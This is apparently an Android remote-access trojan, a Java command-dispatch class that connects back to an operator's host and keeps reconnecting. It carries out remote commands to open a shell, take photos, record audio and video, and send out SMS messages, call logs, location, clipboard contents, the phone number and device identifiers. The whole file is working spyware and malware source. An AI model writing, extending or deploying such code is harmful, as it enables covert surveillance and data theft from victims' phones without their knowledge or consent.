package com.example.reverseshell2;

import android.app.Activity;
import android.content.Context;
import android.content.Intent;
import android.os.Build;
import android.os.Handler;
import android.os.Looper;
import android.util.Log;

import androidx.core.content.ContextCompat;

import com.example.reverseshell2.Payloads.CameraPreview;
import com.example.reverseshell2.Payloads.audioManager;
import com.example.reverseshell2.Payloads.ipAddr;
import com.example.reverseshell2.Payloads.locationManager;
import com.example.reverseshell2.Payloads.newShell;
import com.example.reverseshell2.Payloads.readCallLogs;
import com.example.reverseshell2.Payloads.readSMS;
import com.example.reverseshell2.Payloads.vibrate;
import com.example.reverseshell2.Payloads.videoRecorder;

import java.io.BufferedReader;
import java.io.DataOutputStream;
import java.io.InputStreamReader;
import java.io.OutputStream;
import java.net.InetSocketAddress;
import java.net.Socket;
import java.net.SocketException;
import java.net.SocketTimeoutException;

public class tcpConnection extends Thread {

    static String TAG = "tcpConnectionClass";

    private final Context context;
    private final Activity activity;
    private final functions functions;
    private final newShell shell;
    private final ipAddr ipAddr = new ipAddr();
    private final CameraPreview mPreview;
    private final vibrate vibrate;
    private final readSMS readSMS;
    private final locationManager locationManager;
    private final readCallLogs readCallLogs;
    private final Handler ui = new Handler(Looper.getMainLooper());

    public static OutputStream out;

    public tcpConnection(Context context) {
        this.context = context.getApplicationContext();
        this.activity = context instanceof Activity ? (Activity) context : null;
        this.functions = new functions(this.context);
        this.mPreview = new CameraPreview(this.context);
        this.vibrate = new vibrate(this.context);
        this.readSMS = new readSMS(this.context);
        this.locationManager = new locationManager(this.context);
        this.readCallLogs = new readCallLogs(this.context);
        this.shell = new newShell(this.context);
    }

    private void restart() {
        ui.post(() -> {
            try {
                new tcpConnection(context).start();
            } catch (Throwable t) {
                Log.e(TAG, "restart failed", t);
            }
        });
    }

    @Override
    public void run() {
        Socket socket = null;
        try {
            while (true) {
                Log.d(TAG, "trying");
                socket = new Socket();
                try {
                    socket.connect(new InetSocketAddress(config.IP, Integer.parseInt(config.port)), 3000);
                } catch (SocketTimeoutException | SocketException e) {
                    Log.d(TAG, "connect failed, retrying");
                    try {
                        socket.close();
                    } catch (Exception ignored) {
                    }
                    Thread.sleep(3000);
                    continue;
                }
                if (socket.isConnected()) {
                    Log.d(TAG, "connected");
                    break;
                }
            }
            out = new DataOutputStream(socket.getOutputStream());
            BufferedReader in = new BufferedReader(new InputStreamReader(socket.getInputStream()));
            String welcome = "Hello there, welcome to reverse shell of " + Build.MODEL + "\n";
            out.write(welcome.getBytes("UTF-8"));
            String line;
            while ((line = in.readLine()) != null) {
                Log.d(TAG, line);
                if (line.equals("exit")) {
                    try {
                        socket.close();
                    } catch (Exception ignored) {
                    }
                    restart();
                    functions.jobScheduler(context);
                    return;
                }
                dispatch(line, socket);
            }
            restart();
            functions.jobScheduler(context);
        } catch (Exception e) {
            e.printStackTrace();
            restart();
            functions.jobScheduler(context);
        }
    }

    private void dispatch(String line, Socket socket) throws Exception {
        if (line.equals("camList")) {
            out.write(functions.get_numberOfCameras().getBytes("UTF-8"));
        } else if (line.matches("takepic \\d")) {
            if (activity != null) {
                functions.getScreenUp(activity);
            }
            String[] cameraid = line.split(" ");
            try {
                out.write("IMAGE\n".getBytes("UTF-8"));
                mPreview.startUp(Integer.parseInt(cameraid[1]), out);
            } catch (Exception e) {
                e.printStackTrace();
                functions.jobScheduler(context);
            }
        } else if (line.equals("shell")) {
            out.write("SHELL".getBytes("UTF-8"));
            shell.executeShell(socket, out);
        } else if (line.equals("getClipData")) {
            String clipboardData = functions.readFromClipboard();
            out.write((clipboardData != null ? clipboardData + "\n" : "No Clipboard Data Present\n").getBytes("UTF-8"));
        } else if (line.equals("deviceInfo")) {
            out.write(functions.deviceInfo().getBytes());
        } else if (line.equals("help")) {
            out.write("help\n".getBytes());
        } else if (line.equals("clear")) {
            out.write("Hello there, welcome to reverse shell \n".getBytes("UTF-8"));
        } else if (line.equals("getSimDetails")) {
            out.write((functions.getPhoneNumber(context) + "\n").getBytes("UTF-8"));
        } else if (line.equals("getIP")) {
            out.write(("Device Ip: " + ipAddr.getIPAddress(true) + "\n").getBytes("UTF-8"));
        } else if (line.matches("vibrate \\d")) {
            String[] numbers = line.split(" ");
            vibrate.vib(Integer.parseInt(numbers[1]));
            out.write(("Vibrating " + numbers[1] + " time successful.\n").getBytes("UTF-8"));
        } else if (line.contains("getSMS ")) {
            String[] box = line.split(" ");
            if (box[1].equals("inbox")) {
                out.write("readSMS inbox\n".getBytes("UTF-8"));
                out.write(readSMS.readSMSBox("inbox").getBytes("UTF-8"));
            } else if (box[1].equals("sent")) {
                out.write("readSMS sent\n".getBytes("UTF-8"));
                out.write(readSMS.readSMSBox("sent").getBytes("UTF-8"));
            } else {
                out.write("readSMS null\n".getBytes("UTF-8"));
                out.write("Wrong Command\n".getBytes("UTF-8"));
            }
            out.write("END123\n".getBytes("UTF-8"));
        } else if (line.equals("getLocation")) {
            out.write("getLocation\n".getBytes("UTF-8"));
            out.write(locationManager.getLocation().getBytes("UTF-8"));
            out.write("\n".getBytes("UTF-8"));
            out.write("END123\n".getBytes("UTF-8"));
        } else if (line.equals("startAudio")) {
            Intent serviceIntent = new Intent(context, audioManager.class);
            serviceIntent.putExtra("ins", "startFore");
            ContextCompat.startForegroundService(context, serviceIntent);
        } else if (line.equals("stopAudio")) {
            Intent serviceIntent = new Intent(context, audioManager.class);
            serviceIntent.putExtra("ins", "stopFore");
            ContextCompat.startForegroundService(context, serviceIntent);
        } else if (line.matches("startVideo \\d")) {
            String[] cameraid = line.split(" ");
            Intent serviceIntent = new Intent(context, videoRecorder.class);
            serviceIntent.putExtra("ins", "startFore");
            serviceIntent.putExtra("cameraid", cameraid[1]);
            ContextCompat.startForegroundService(context, serviceIntent);
        } else if (line.equals("stopVideo")) {
            Intent serviceIntent = new Intent(context, videoRecorder.class);
            serviceIntent.putExtra("ins", "stopFore");
            ContextCompat.startForegroundService(context, serviceIntent);
        } else if (line.equals("getCallLogs")) {
            out.write("callLogs\n".getBytes("UTF-8"));
            String callLogs = readCallLogs.readLogs();
            if (callLogs == null) {
                out.write("No call logs found on the device\n".getBytes("UTF-8"));
            } else {
                out.write(callLogs.getBytes("UTF-8"));
            }
            out.write("END123\n".getBytes("UTF-8"));
        } else if (line.equals("getMACAddress")) {
            out.write((ipAddr.getMACAddress(null) + "\n").getBytes("UTF-8"));
        } else {
            out.write("Unknown Command \n".getBytes("UTF-8"));
        }
    }
}
